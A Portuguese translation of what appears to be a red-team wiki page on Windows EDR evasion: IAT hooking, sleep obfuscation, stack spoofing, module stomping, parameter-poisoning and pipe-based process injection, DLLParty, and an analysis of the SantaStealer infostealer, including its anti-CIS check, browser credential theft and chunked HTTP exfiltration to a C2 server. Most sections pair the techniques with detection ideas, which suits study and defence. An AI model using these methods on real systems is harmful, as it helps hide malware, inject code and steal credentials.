- Enquanto a DLL hospedeira é carregada, percorra seu IMAGE_IMPORT_DESCRIPTOR e aplique patches às entradas da IAT das importações visadas (por exemplo, CreateProcessA/W, CreateThread, LoadLibraryA/W, VirtualAlloc) para apontarem para wrappers PIC enxutos.
- Cada wrapper PIC executa evasões antes de chamar a API real por meio de um salto final. As evasões típicas incluem:
  - Mascarar/desmascarar a memória ao redor da chamada (por exemplo, criptografar regiões do beacon, RWX→RX, alterar nomes/permissões de páginas) e depois restaurar o estado após a chamada.
  - Falsificação da pilha de chamadas: construa uma pilha benigna e faça a transição para a API de destino, de modo que a análise da pilha de chamadas identifique os quadros esperados.<sup>[[9]](#references)</sup>
- Para garantir a compatibilidade, exporte uma interface para que um script Aggressor (ou equivalente) possa registrar quais APIs interceptar para Beacon, BOFs e DLLs de pós-exploração.

Por que usar hooking da IAT neste caso
- Funciona com qualquer código que use a importação interceptada, sem modificar o código da ferramenta nem depender do Beacon para intermediar APIs específicas.
- Abrange DLLs de pós-exploração: interceptar LoadLibrary* permite capturar carregamentos de módulos (por exemplo, System.Management.Automation.dll, clr.dll) e aplicar as mesmas evasões de mascaramento/da pilha às chamadas de API deles.
- Restabelece o uso confiável de comandos de pós-exploração que criam processos diante de detecções baseadas na pilha de chamadas, por meio de wrappers para CreateProcessA/W.

Esboço mínimo de hook da IAT (pseudocódigo em C/C++ para x64)
```c
// For each IMAGE_IMPORT_DESCRIPTOR
//  For each thunk in the IAT
//    if imported function == "CreateProcessA"
//       WriteProcessMemory(local): IAT[idx] = (ULONG_PTR)Pic_CreateProcessA_Wrapper;
// Wrapper performs: mask(); stack_spoof_call(real_CreateProcessA, args...); unmask();
```
Observações
- Aplique o patch após as relocações/ASLR e antes do primeiro uso da importação. Carregadores reflexivos como TitanLdr/AceLdr demonstram o hooking durante o DllMain do módulo carregado.
- Mantenha os wrappers pequenos e compatíveis com PIC; resolva a API verdadeira usando o valor original da IAT capturado antes da aplicação do patch ou por meio de LdrGetProcedureAddress.
- Use transições RW → RX para o PIC e evite deixar páginas graváveis e executáveis.

Stub de falsificação da pilha de chamadas
- Stubs PIC no estilo Draugr constroem uma cadeia de chamadas falsa (endereços de retorno em módulos benignos) e então desviam para a API real.
- Isso contorna detecções que esperam pilhas canônicas do Beacon/BOFs ao chamar APIs sensíveis.
- Combine com técnicas de corte de pilha/costura de pilha para chegar dentro dos quadros esperados antes do prólogo da API.

Integração operacional
- Anexe o carregador refletivo às DLLs pós-ex para que o PIC e os hooks sejam inicializados automaticamente quando a DLL for carregada.
- Use um script Aggressor para registrar as APIs de destino, para que o Beacon e os BOFs se beneficiem de forma transparente do mesmo caminho de evasão, sem alterações no código.

Considerações sobre detecção/DFIR
- Integridade da IAT: entradas que apontam para endereços que não pertencem a imagens (heap/anônimos); verificação periódica dos ponteiros de importação.
- Anomalias na pilha: endereços de retorno que não pertencem a imagens carregadas; transições abruptas para PIC que não pertence a imagens; ancestralidade inconsistente de RtlUserThreadStart.
- Telemetria do carregador: gravações na IAT dentro do processo, atividade precoce de DllMain que modifica thunks de importação, regiões RX inesperadas criadas durante o carregamento.
- Evasão do carregamento de imagens: se estiver usando hooks em LoadLibrary*, monitore carregamentos suspeitos de assemblies de automação/clr correlacionados com eventos de mascaramento de memória.

Componentes básicos e exemplos relacionados
- Carregadores refletivos que aplicam patches à IAT durante o carregamento (por exemplo, TitanLdr, AceLdr)
- Hooks de mascaramento de memória (por exemplo, simplehook) e PIC com corte de pilha (stackcutting)
- Stubs de falsificação da pilha de chamadas do PIC (por exemplo, Draugr)


## <span class="translation-source-anchor" id="import-time-iat-hooking--sleep-obfuscation-crystal-palacepico"></span>Hooks da IAT no momento da importação + ofuscação do sono (Crystal Palace/PICO)

### <span class="translation-source-anchor" id="import-time-iat-hooks-via-a-resident-pico"></span>Hooks da IAT no momento da importação por meio de um PICO residente

Se você controla um carregador refletivo, pode aplicar hooks às importações **durante** `ProcessImports()`, substituindo o ponteiro `GetProcAddress` do carregador por um resolvedor personalizado que verifica primeiro os hooks:<sup>[[6]](#references)[[7]](#references)[[8]](#references)</sup>

- Crie um **PICO residente** (objeto PIC persistente) que permaneça ativo após o PIC transitório do carregador se liberar.
- Exporte uma função `setup_hooks()` que substitui o resolvedor de importações do carregador (por exemplo, `funcs.GetProcAddress = _GetProcAddress`).
- Em `_GetProcAddress`, ignore as importações por ordinal e use uma busca de hooks baseada em hash, como `__resolve_hook(ror13hash(name))`. Se houver um hook, retorne-o; caso contrário, delegue para o `GetProcAddress` real.
- Registre os destinos dos hooks no momento da vinculação com entradas Crystal Palace `addhook "MODULE$Func" "hook"`. O hook permanece válido porque está dentro do PICO residente.

Isso proporciona **redirecionamento da IAT no momento da importação** , sem aplicar patches à seção de código da DLL carregada após o carregamento.

### <span class="translation-source-anchor" id="forcing-hookable-imports-when-the-target-uses-peb-walking"></span>Forçar importações compatíveis com hooks quando o destino usa busca na PEB

Os hooks no momento da importação só são acionados se a função estiver de fato na IAT do destino. Se um módulo resolver APIs por meio de busca na PEB + hash (sem uma entrada de importação), force uma importação real para que o caminho `ProcessImports()` do carregador a detecte:

- Substitua a resolução de exportações por hash (por exemplo, `GetSymbolAddress(..., HASH_FUNC_WAIT_FOR_SINGLE_OBJECT)`) por uma referência direta, como `&WaitForSingleObject`.
- O compilador emite uma entrada IAT, permitindo a interceptação quando o carregador reflexivo resolve as importações.

### <span class="translation-source-anchor" id="ekko-style-sleepidle-obfuscation-without-patching-sleep"></span>Ofuscação de suspensão/ociosidade no estilo Ekko sem corrigir `Sleep()`

Em vez de corrigir `Sleep`, use um hook nas **primitivas reais de espera/IPC** usadas pelo implante (`WaitForSingleObject(Ex)`, `WaitForMultipleObjects`, `ConnectNamedPipe`). Para esperas longas, envolva a chamada em uma cadeia de ofuscação no estilo Ekko que criptografa a imagem na memória durante a ociosidade:<sup>[[31]](#references)[[27]](#references)</sup>

- Use `CreateTimerQueueTimer` para agendar uma sequência de callbacks que chamam `NtContinue` com quadros `CONTEXT` preparados.
- Cadeia típica (x64): definir a imagem como `PAGE_READWRITE` → criptografar com RC4 via `advapi32!SystemFunction032` em toda a imagem mapeada → realizar a espera bloqueante → descriptografar com RC4 → **restaurar as permissões por seção** percorrendo as seções PE → sinalizar a conclusão.
- `RtlCaptureContext` fornece um modelo `CONTEXT`; clone-o em vários quadros e defina os registradores (`Rip/Rcx/Rdx/R8/R9`) para invocar cada etapa.

Detalhe operacional: retorne “sucesso” para esperas longas (por exemplo, `WAIT_OBJECT_0`) para que o chamador continue enquanto a imagem está mascarada. Esse padrão oculta o módulo dos scanners durante períodos de ociosidade e evita a assinatura clássica de “`Sleep()` corrigido”.

Ideias de detecção (baseadas em telemetria)
- Rajadas de callbacks de `CreateTimerQueueTimer` apontando para `NtContinue`.
- `advapi32!SystemFunction032` usado em buffers contíguos grandes, do tamanho de uma imagem.
- `VirtualProtect` aplicado a um intervalo amplo, seguido pela restauração personalizada de permissões por seção.

### <span class="translation-source-anchor" id="runtime-cfg-registration-for-sleep-obfuscation-gadgets"></span>Registro de CFG em tempo de execução para gadgets de ofuscação de suspensão

Em destinos com CFG habilitado, o primeiro salto indireto para um gadget no meio de uma função, como `jmp [rbx]` ou `jmp rdi`, geralmente causa a falha do processo com `STATUS_STACK_BUFFER_OVERRUN`, pois o gadget não está presente nos metadados de CFG do módulo. Para manter cadeias no estilo Ekko/Kraken em execução dentro de processos reforçados:<sup>[[30]](#references)</sup>

- Registre todos os destinos indiretos usados pela cadeia com `NtSetInformationVirtualMemory(..., VmCfgCallTargetInformation, ...)` e entradas `CFG_CALL_TARGET_VALID`.
- Para endereços dentro de imagens carregadas (`ntdll`, `kernel32`, `advapi32`), a `MEMORY_RANGE_ENTRY` deve começar na **base da imagem** e abranger o **tamanho total da imagem**.
- Para regiões mapeadas manualmente/PIC/alteradas, use a **base da alocação** e o tamanho da alocação.
- Marque não apenas o gadget de despacho, mas também as exportações alcançadas indiretamente (`NtContinue`, `SystemFunction032`, `VirtualProtect`, `GetThreadContext`, `SetThreadContext`, chamadas de sistema de espera/evento) e quaisquer seções executáveis controladas pelo invasor que se tornarão destinos indiretos.

Isso transforma cadeias de suspensão no estilo ROP/JOP, que “só funcionam em processos sem CFG”, em uma primitiva reutilizável para `explorer.exe`, navegadores, `svchost.exe` e outros endpoints compilados com `/guard:cf`.

### <span class="translation-source-anchor" id="cet-safe-stack-spoofing-for-sleeping-threads"></span>Falsificação de pilha compatível com CET para threads suspensas

A substituição completa de `CONTEXT` é ruidosa e pode falhar em sistemas com Shadow Stack do CET, porque um `Rip` falsificado ainda precisa corresponder à pilha shadow de hardware. Um padrão mais seguro para mascarar a suspensão é:<sup>[[30]](#references)</sup>

- Escolha outra thread no mesmo processo e leia os limites da pilha do `NT_TIB` / TEB (`StackBase`, `StackLimit`) por meio de `NtQueryInformationThread`.
- Faça backup do TEB/TIB real da thread atual.
- Capture o contexto real de sono com `GetThreadContext`.
- Copie **apenas** o `Rip` real para o contexto falsificado, mantendo intacto o estado da `Rsp`/pilha falsificado.
- Durante a janela de sono, copie o `NT_TIB` da thread falsificada para o TEB atual, para que os percursos da pilha sejam desenrolados dentro de um intervalo legítimo de pilha.
- Após a conclusão da espera, restaure o TIB e o contexto originais da thread.

Isso preserva um ponteiro de instrução consistente com CET enquanto engana os percursos de pilha do EDR que confiam nos metadados de pilha do TEB para validar os desenrolamentos.

### <span class="translation-source-anchor" id="apc-based-alternative-kraken-mask"></span>Alternativa baseada em APC: Kraken Mask

Se o despacho por fila de temporizadores tiver uma assinatura muito característica, a mesma sequência de suspensão, criptografia, falsificação e restauração poderá ser executada a partir de uma thread auxiliar suspensa, usando APCs enfileiradas:<sup>[[27]](#references)</sup>

- Crie uma thread auxiliar com `NtTestAlert` como ponto de entrada.
- Enfileire quadros `CONTEXT`/APCs preparados com `NtQueueApcThread` e processe-os com `NtAlertResumeThread`.
- Armazene o estado da cadeia no heap em vez de na pilha auxiliar para evitar esgotar a pilha padrão de 64 KB da thread.
- Use `NtSignalAndWaitForSingleObject` para sinalizar atomicamente o evento de início e bloquear.
- Suspenda a thread principal antes de restaurar o TIB/contexto (`NtSuspendThread` → restaurar → `NtResumeThread`) para reduzir a janela de corrida durante a qual um scanner poderia detectar uma pilha parcialmente restaurada.

Isso substitui a assinatura `CreateTimerQueueTimer` + `NtContinue` por uma assinatura de thread auxiliar/APC, mantendo os mesmos objetivos de mascaramento RC4 e falsificação de pilha.

Ideias adicionais de detecção
- `NtSetInformationVirtualMemory` com `VmCfgCallTargetInformation` pouco antes de suspensões, esperas ou despachos de APC.
- `GetThreadContext`/`SetThreadContext` envolvidos em `WaitForSingleObject(Ex)`, `NtWaitForSingleObject`, `NtSignalAndWaitForSingleObject` ou `ConnectNamedPipe`.
- `NtQueryInformationThread` seguido de gravações diretas nos limites de pilha do TEB/TIB da thread atual.
- Cadeias `NtQueueApcThread`/`NtAlertResumeThread` que chegam indiretamente a `SystemFunction032`, `VirtualProtect` ou auxiliares de restauração de permissões de seção.
- Uso repetido de assinaturas curtas de gadgets, como `FF 23` (`jmp [rbx]`) ou `FF E7` (`jmp rdi`), como pontos de desvio de despacho dentro de módulos assinados.


## <span class="translation-source-anchor" id="precision-module-stomping"></span>Esmagamento preciso de módulos

O esmagamento de módulos executa cargas úteis na **seção `.text` de uma DLL já mapeada dentro do processo de destino** , em vez de alocar memória executável privada evidente ou carregar uma nova DLL sacrificial. O alvo da sobrescrita deve ser uma **imagem carregada e respaldada em disco** , cujo espaço de código possa acomodar a carga útil sem corromper caminhos de código de que o processo ainda precisa.<sup>[[1]](#references)[[2]](#references)</sup>

### <span class="translation-source-anchor" id="reliable-target-selection"></span>Seleção confiável do alvo

O esmagamento ingênuo de módulos comuns, como `uxtheme.dll` ou `comctl32.dll`, é frágil: a DLL pode não estar carregada no processo remoto, e uma região de código pequena demais fará o processo falhar. Um fluxo de trabalho mais confiável é:

1. Enumere os módulos do processo de destino e mantenha uma **lista de inclusão contendo apenas nomes** das DLLs já carregadas.
2. Crie primeiro o payload e registre seu **tamanho exato em bytes**.
3. Examine as DLLs candidatas no disco e compare **`.text` `Misc_VirtualSize`** da seção PE com o tamanho do payload. Isso importa mais do que o tamanho do arquivo porque reflete o tamanho da seção executável **quando mapeada na memória**.
4. Analise a **Export Address Table (EAT)** e escolha o RVA de uma função exportada como deslocamento inicial do stomp.
5. Calcule o **raio de impacto**: se o payload exceder os limites da função selecionada, ele sobrescreverá as exportações adjacentes dispostas depois dela na memória.

Helpers típicos de reconhecimento/seleção encontrados na prática:

```cmd
list-process-dlls.exe -p <PID> -n -o c:\payloads\modules.txt
python find-stompable-dlls.py -d c:\Windows\System32 -i c:\payloads\modules.txt <payload_size>
python dump-exports.py -f <dll_path>
python blast-radius.py -f <dll_path> -fnc <export_name> -s <payload_size>
```

Observações operacionais
- Prefira DLLs **já carregadas** no processo remoto para evitar a telemetria de `LoadLibrary`/carregamentos inesperados de imagens.
- Prefira exportações raramente executadas pelo aplicativo de destino; caso contrário, os caminhos normais de código podem acessar os bytes sobrescritos antes ou depois da criação da thread.
- Implantes grandes geralmente exigem mudar a incorporação do shellcode de um literal de string para um **inicializador de matriz de bytes/com chaves** , para que o buffer inteiro seja representado corretamente no código-fonte do injetor.

Ideias de detecção
- Gravações remotas em **páginas executáveis respaldadas por imagem** (`MEM_IMAGE`, `PAGE_EXECUTE*`), em vez das alocações privadas RWX/RX mais comuns.
- Pontos de entrada de exportações cujos bytes na memória já não correspondem aos do arquivo de origem no disco.
- Threads remotas ou desvios de contexto que iniciam a execução dentro de uma exportação de DLL legítima cujos primeiros bytes foram modificados recentemente.
- Sequências suspeitas de `VirtualProtect(Ex)` / `WriteProcessMemory` em páginas `.text` de DLLs, seguidas pela criação de uma thread.

## <span class="translation-source-anchor" id="process-parameter-poisoning-p3"></span>Envenenamento de parâmetros do processo (P3)

O envenenamento de parâmetros do processo (P3) é uma técnica de **injeção de processo / evasão de EDR** que evita o caminho clássico de gravação remota (`VirtualAllocEx` + `WriteProcessMemory`). Em vez de copiar bytes para um destino já em execução, ela explora o fato de que o Windows **copia parâmetros de inicialização selecionados de `CreateProcessW` para o processo filho** e os armazena em `PEB->ProcessParameters` (`RTL_USER_PROCESS_PARAMETERS`).<sup>[[28]](#references)[[29]](#references)</sup>

### <span class="translation-source-anchor" id="poisonable-carriers-copied-by-createprocessw"></span>Dados portadores suscetíveis a envenenamento, copiados por `CreateProcessW`

Os dados portadores úteis são:

- `lpCommandLine` → `RTL_USER_PROCESS_PARAMETERS.CommandLine`
- `lpEnvironment` (com `CREATE_UNICODE_ENVIRONMENT`) → `RTL_USER_PROCESS_PARAMETERS.Environment`
- `STARTUPINFO.lpReserved` → `RTL_USER_PROCESS_PARAMETERS.ShellInfo`

Restrições práticas dos dados portadores:

- `lpCommandLine` deve apontar para uma **memória gravável** para `CreateProcessW` e tem o limite de **32.767 caracteres Unicode** , incluindo o terminador nulo.
- `lpEnvironment` deve ser um bloco de ambiente Unicode composto por strings `NAME=VALUE\0` consecutivas e terminado por um `\0` adicional.
- `lpReserved` está oficialmente reservado, portanto o mapeamento `ShellInfo` deve ser tratado como um detalhe de implementação, e não como um contrato documentado estável.

Isso transforma a criação normal de processos na **primitiva de transferência de payload**. O operador cria o processo filho com dados de inicialização controlados pelo atacante e deixa o Windows realizar a cópia entre processos.

### <span class="translation-source-anchor" id="remote-lookup-flow-without-remote-write-apis"></span>Fluxo de consulta remota sem APIs de gravação remota

Após a criação do processo filho, localize o buffer copiado usando primitivas de **somente leitura** :

1. `NtQueryInformationProcess(ProcessBasicInformation)` → obter `PROCESS_BASIC_INFORMATION.PebBaseAddress`
2. Ler o `PEB` remoto
3. Seguir `PEB.ProcessParameters`
4. Ler `RTL_USER_PROCESS_PARAMETERS`
5. Usar o ponteiro selecionado:
   - `parameters.CommandLine.Buffer`
   - `parameters.Environment`
   - `parameters.ShellInfo.Buffer`

Fluxo mínimo:

```c
NtQueryInformationProcess(hProcess, ProcessBasicInformation, &pbi, sizeof(pbi), &retLen);
NtReadVirtualMemoryEx(hProcess, pbi.PebBaseAddress, &peb, sizeof(peb), &bytesRead, 0);
NtReadVirtualMemoryEx(hProcess, peb.ProcessParameters, &params, sizeof(params), &bytesRead, 0);
// params.CommandLine.Buffer / params.Environment / params.ShellInfo.Buffer
```

### <span class="translation-source-anchor" id="executing-the-copied-parameter-buffer"></span>Executar o buffer de parâmetros copiado

A região de parâmetros copiada normalmente é `RW`, e não executável. Uma cadeia P3 comum é:

1. Criar o processo normalmente (não suspenso)
2. Tornar executável a página de parâmetros escolhida com `NtProtectVirtualMemory` / `VirtualProtectEx`
3. Reutilizar o identificador do thread principal já retornado em `PROCESS_INFORMATION`
4. Redirecionar a execução com `NtSetContextThread` (`CONTEXT_CONTROL`, sobrescrever `RIP`)

Ao contrário dos fluxos clássicos de sequestro de thread, isso **não exige** `SuspendThread` / `ResumeThread`; o contexto pode ser alterado diretamente no identificador do thread principal retornado.

Isso evita várias APIs comumente monitoradas para injeção:

- `VirtualAllocEx` / `NtAllocateVirtualMemory(Ex)`
- `WriteProcessMemory` / `NtWriteVirtualMemory`
- `CreateRemoteThread` / `NtCreateThreadEx`
- frequentemente também `SuspendThread` / `ResumeThread`

### <span class="translation-source-anchor" id="null-byte-limitation-and-staged-shellcode"></span>Limitação de bytes nulos e shellcode em estágios

Os três meios de transporte são **dados de string ou semelhantes a strings**, portanto, um payload bruto que contenha `0x00` é truncado durante a transferência. Uma solução prática é usar um **primeiro estágio sem bytes nulos** que reconstrói constantes em tempo de execução e, em seguida, carrega um segundo estágio arbitrário.

Um padrão simples é a síntese de constantes baseada em XOR:

```asm
mov rax, XOR_A
mov r15, XOR_B
xor rax, r15 ; result = desired value, without embedding 0x00 bytes
```

Isso permite que o primeiro estágio crie strings na pilha, argumentos de API, caminhos de DLL ou um carregador de shellcode de segundo estágio sem incorporar bytes nulos no parâmetro transportado.

### <span class="translation-source-anchor" id="stack-based-api-calls-from-the-first-stage"></span>Chamadas de API baseadas na pilha a partir do primeiro estágio

Quando o primeiro estágio precisa chamar APIs como `LoadLibraryA`, ele pode:

- colocar a string/o buffer na pilha do processo de destino
- reservar o **espaço shadow de 32 bytes do x64**
- definir `RCX`, `RDX`, `R8`, `R9` como constantes ou ponteiros relativos a `RSP`
- manter `RSP` **alinhado a 16 bytes** antes da chamada

Em seguida, um segundo estágio pode ser copiado da pilha para uma alocação `PAGE_READWRITE`, alterada para `PAGE_EXECUTE_READ` com `VirtualProtect` e executada por meio de um salto, evitando uma alocação RWX direta.

### <span class="translation-source-anchor" id="detection-ideas"></span>Ideias de detecção

Boas oportunidades de detecção mencionadas pelos autores:

- `VirtualProtectEx` / `NtProtectVirtualMemory` tornando **executáveis as páginas dos parâmetros do processo**
- essa alteração de proteção seguida por `SetThreadContext` / `NtSetContextThread`
- leituras remotas de `PEB` e, em seguida, de `RTL_USER_PROCESS_PARAMETERS`
- valores de `lpCommandLine`, `lpEnvironment` ou `STARTUPINFO.lpReserved` excepcionalmente longos ou com alta entropia durante a criação do processo

### <span class="translation-source-anchor" id="notes"></span>Observações

- P3 é um **truque de transferência entre processos**, não uma primitiva de execução completa por si só: o parâmetro copiado ainda exige uma alteração das permissões para execução e um método de redirecionamento da execução.
- `RtlCreateProcessReflection` / Dirty Vanity foi considerado pelos autores, mas rejeitado porque internamente chega a primitivas suspeitas, como `NtWriteVirtualMemory` e `NtCreateThreadEx`.

Para a entrega de payload a um processo do Windows **existente** por meio de descrições de thread, seguida pelo sequestro do endereço de retorno de uma thread em espera, consulte [Chamadas por nome de thread e sequestro de threads em espera](windows-process-injection-thread-name-calling-waiting-thread-hijacking.md).

## <span class="translation-source-anchor" id="console-stdin-pipe-injection"></span>Injeção por pipe de STDIN do console

Um processo filho de console interativo também pode ser usado como **primitiva de transferência de payload**. O injetor redireciona a entrada padrão do filho para um pipe e envia um marcador seguido de shellcode. Depois que o programa de console lê os dados para sua própria memória privada, o injetor localiza esse buffer, torna-o executável e redireciona para ele uma thread do processo filho. Isso evita `VirtualAllocEx` e `WriteProcessMemory`, mas ainda é injeção de processo, não uma forma geral de contornar o EDR.<sup>[[41]](#references)</sup>

Apesar da descrição de "pipe nomeado", a implementação de referência chama `CreatePipe`, que cria um **pipe anônimo**. O Windows implementa pipes anônimos com objetos de pipe nomeados exclusivamente de forma interna, mas a PoC não escolhe um caminho `\\.\pipe\<name>` nem chama `CreateNamedPipe`. Ela cria identificadores herdáveis com um descritor de segurança padrão, coloca o identificador de leitura em `STARTUPINFO.hStdInput`, define `STARTF_USESTDHANDLES` e inicia um novo processo filho com a herança de identificadores habilitada. Portanto, esta PoC inicia o executável de console fornecido; ela não conecta seu pipe a um processo existente.<sup>[[41]](#references)[[42]](#references)[[43]](#references)</sup>

### <span class="translation-source-anchor" id="reference-workflow"></span>Fluxo de trabalho de referência

A implementação usa a seguinte sequência:<sup>[[41]](#references)</sup>

1. Crie pares de pipes anônimos para o `STDIN` e o `STDOUT` do processo filho. Desative a herança nos dois handles do lado do processo pai e feche as cópias dos handles do lado do processo filho no pai após a criação do processo.
2. Inicie um executável interativo, como `netsh.exe` ou `nslookup.exe`, com `CREATE_NEW_CONSOLE`. O processo filho herda os handles padrão redirecionados.
3. Envie o array binário completo `rawData` com `WriteFile` pelo handle `STDIN` do lado do processo pai. O programa de console consome os bytes e mantém uma cópia em uma de suas regiões privadas confirmadas.
4. Percorra o espaço de endereçamento do processo filho com `VirtualQueryEx`, leia regiões candidatas `MEM_PRIVATE` com `ReadProcessMemory` e procure o marcador no início de `rawData`.
5. Altere o buffer encontrado para `PAGE_EXECUTE_READWRITE` com `VirtualProtectEx`.
6. Identifique a thread principal, suspenda-a, defina `RIP` como `found_address + 0x19` com `NtSetContextThread` e retome a thread.

```powershell
InjectSetConsole.exe C:\Windows\System32\netsh.exe
```

A implementação fornecida é específica para x64: ela modifica `CONTEXT.Rip`, e seu payload incorporado é shellcode x64. `rawData` começa com um marcador de 25 bytes, portanto os bytes executáveis começam no deslocamento hexadecimal `0x19`. Ao substituir o payload, preserve esse layout ou atualize juntos o marcador, o vetor de busca, o tamanho do array e o deslocamento de execução. Os comentários do código-fonte também listam `0x0A`, `0x0D` e `0x1A` como caracteres inválidos. Esse fluxo de trabalho não altera o token nem os privilégios do processo filho.<sup>[[41]](#references)</sup>

Para ver auxiliares nativos pequenos e padrões de compilação de payloads, consulte [Payloads C para Windows](windows-local-privilege-escalation/windows-c-payloads.md).

## <span class="translation-source-anchor" id="thread-pool-callback-dll-injection-without-shellcode-dllparty"></span>Injeção de DLL por callback de pool de threads sem shellcode (DLLParty)

O DLLParty adapta a injeção de pool de threads no estilo PoolParty para fazer com que um worker existente do processo de destino chame `LoadLibraryA`, em vez de executar um stub de callback injetado. Seu mecanismo de despacho é um `TP_DIRECT` de conclusão enfileirado na porta de conclusão de E/S do pool de destino. Isso não contorna as permissões do processo: a PoC chama `OpenProcess(PROCESS_ALL_ACCESS)` e precisa de memória de destino legível e gravável, além de handles duplicáveis da fábrica de workers e da porta de conclusão.<sup>[[46]](#references)[[47]](#references)</sup>

No Windows x64, o worker passa um ponteiro para a instância `TP_CALLBACK_INSTANCE` alocada na pilha em `RCX`, o primeiro argumento do callback. `LoadLibraryA` interpreta esse mesmo ponteiro como um `LPCSTR`. No caminho testado, `TppWorkerThread` constrói o ponteiro em `RSP+0x178`, enquanto sua primeira gravação comum nesse objeto ocorre em `RSP+0x1d0`. Assim, um caminho de DLL terminado em nulo que caiba nesse prefixo de 0x58 bytes pode ocupar o início da instância sem ser sobrescrito antes do despacho. Esta é uma observação específica da compilação, não uma garantia documentada da ABI do Windows.<sup>[[46]](#references)[[47]](#references)</sup>

O fluxo de trabalho de referência é:<sup>[[46]](#references)[[47]](#references)</sup>

1. Enumere os handles do destino com `NtQuerySystemInformation(SystemHandleInformation)` e identifique `TpWorkerFactory` consultando os tipos de objeto. Duplique um handle da fábrica de workers e consulte `WorkerFactoryBasicInformation`; `StartParameter` fornece o `TP_POOL` remoto. Ignore fábricas com `TotalWorkerCount == 0`.
2. Leia `TP_POOL.CompletionPort` e percorra a lista privada de workers do pool. Na versão testada do Windows 10 19045 x64 (`ntdll.dll 10.0.19041.4842`), o início fica em `pool+0x60`; cada link fica em `worker+0x10`, portanto o slot da instância de callback em `worker+0x38` equivale a `link+0x28`. A PoC verifica o alinhamento dos ponteiros, a reciprocidade dos links, a propriedade do pool, IDs de thread diferentes de zero, nós repetidos e um início de lista estável.
3. Grave o caminho da DLL em **todos** os slots de worker recuperados, pois qualquer worker pode consumir a conclusão enfileirada. Coloque um `TP_DIRECT` com `Callback = LoadLibraryA` em memória gravável do processo de destino. A PoC usa `last_slot-0x500` na pilha de um worker em vez de `VirtualAllocEx`; esse deslocamento é experimental e não deve colidir com dados ativos da pilha.
4. Duplique o identificador da porta de conclusão do processo de destino e chame `ZwSetIoCompletion(port, remote_direct, 0, 0, 0)`. O endereço remoto de `TP_DIRECT` é a chave de conclusão. Em seguida, um worker existente chama `LoadLibraryA` com o ponteiro de instância de callback sobrescrito, carregando uma DLL já acessível ao processo de destino.

A PoC recebe um PID de destino (`DLLParty.exe <target_pid>`) e usa um caminho de DLL codificado diretamente em `DLLParty.cpp`; defina um caminho acessível ao processo de destino antes de compilar um executável x64. Ela também usa o endereço de `LoadLibraryA` do próprio processo como callback remoto, portanto pressupõe que esse endereço seja válido no processo de destino. O código não verifica se o comprimento do caminho excede o prefixo de 0x58 bytes, nem se a travessia dos workers encontrou um slot antes de indexar o último elemento. Revalide os deslocamentos privados, o layout da pilha e o espaço gravável para a versão de destino. Omitir `CreateRemoteThreadEx`, shellcode e `VirtualAllocEx` não elimina gravações entre processos nem a telemetria de carregamento de DLL.<sup>[[46]](#references)[[47]](#references)</sup>

## <span class="translation-source-anchor" id="santastealer-tradecraft-for-fileless-evasion-and-credential-theft"></span>Técnicas do SantaStealer para evasão sem arquivos e roubo de credenciais

O SantaStealer (também conhecido como BluelineStealer) ilustra como os ladrões de informações modernos combinam contorno de antivírus, anti-análise e acesso a credenciais em um único fluxo de trabalho.<sup>[[24]](#references)</sup>

### <span class="translation-source-anchor" id="keyboard-layout-gating--sandbox-delay"></span>Filtragem por layout de teclado e atraso em sandbox

- Uma flag de configuração (`anti_cis`) enumera os layouts de teclado instalados por meio de `GetKeyboardLayoutList`. Se um layout cirílico for encontrado, a amostra cria um marcador `CIS` vazio e encerra antes de executar os módulos ladrões, garantindo que nunca seja ativada em regiões excluídas e deixando um artefato útil para a investigação.

```c
HKL layouts[64];
int count = GetKeyboardLayoutList(64, layouts);
for (int i = 0; i < count; i++) {
    LANGID lang = PRIMARYLANGID(HIWORD((ULONG_PTR)layouts[i]));
    if (lang == LANG_RUSSIAN) {
        CreateFileA("CIS", GENERIC_WRITE, 0, NULL, CREATE_ALWAYS, 0, NULL);
        ExitProcess(0);
    }
}
Sleep(exec_delay_seconds * 1000); // config-controlled delay to outlive sandboxes
```

### <span class="translation-source-anchor" id="layered-check_antivm-logic"></span>Lógica em camadas de `check_antivm`

- A variante A percorre a lista de processos, calcula um checksum cumulativo personalizado para cada nome e o compara com listas de bloqueio incorporadas para depuradores e sandboxes; repete o cálculo do checksum para o nome do computador e verifica diretórios de trabalho como `C:\analysis`.
- A variante B inspeciona propriedades do sistema (limite mínimo de contagem de processos, tempo de atividade recente), chama `OpenServiceA("VBoxGuest")` para detectar os complementos do VirtualBox e realiza verificações de tempo em torno de pausas para detectar execução passo a passo. Qualquer detecção interrompe a execução antes do lançamento dos módulos.

### <span class="translation-source-anchor" id="fileless-helper--double-chacha20-reflective-loading"></span>Auxiliar sem arquivos e carregamento reflexivo com ChaCha20 duplo

- A DLL/EXE principal incorpora um auxiliar de credenciais do Chromium que é gravado em disco ou mapeado manualmente na memória; no modo sem arquivos, ele resolve as importações e relocações por conta própria, sem gravar artefatos auxiliares.
- Esse auxiliar armazena uma DLL de segundo estágio criptografada duas vezes com ChaCha20 (duas chaves de 32 bytes e nonces de 12 bytes). Após as duas passagens, ele carrega o blob reflexivamente (sem `LoadLibrary`) e chama as exportações `ChromeElevator_Initialize/ProcessAllBrowsers/Cleanup` derivadas de [ChromElevator](https://github.com/xaitax/Chrome-App-Bound-Encryption-Decryption).<sup>[[25]](#references)</sup>
- As rotinas do ChromElevator usam hollowing reflexivo de processos por chamadas diretas ao sistema para injetar código em um navegador Chromium ativo, herdar chaves de criptografia AppBound e descriptografar senhas, cookies e cartões de crédito diretamente de bancos de dados SQLite, apesar das proteções do ABE.


### <span class="translation-source-anchor" id="modular-in-memory-collection--chunked-http-exfil"></span>Coleta modular em memória e exfiltração HTTP em blocos

- `create_memory_based_log` percorre uma tabela global de ponteiros para funções, `memory_generators`, e cria uma thread para cada módulo habilitado (Telegram, Discord, Steam, capturas de tela, documentos, extensões de navegador etc.). Cada thread grava os resultados em buffers compartilhados e informa a quantidade de arquivos após uma janela de espera de junção de ~45 s.
- Quando tudo termina, o conteúdo é compactado com a biblioteca `miniz` vinculada estaticamente, como `%TEMP%\\Log.zip`. Em seguida, `ThreadPayload1` aguarda 15 s e transmite o arquivo em blocos de 10 MB por HTTP POST para `http://<C2>:6767/upload`, falsificando um limite `multipart/form-data` de navegador (`----WebKitFormBoundary***`). Cada bloco adiciona `User-Agent: upload`, `auth: <build_id>`, `w: <campaign_tag>` opcional e, no último bloco, acrescenta `complete: true` para que o C2 saiba que a remontagem foi concluída.

## <span class="translation-source-anchor" id="references"></span>Referências

- [1] [Técnicas avançadas de evasão: precisão no module stomping](https://medium.com/@toneillcodes/advanced-evasion-tradecraft-precision-module-stomping-b51feb0978fe)
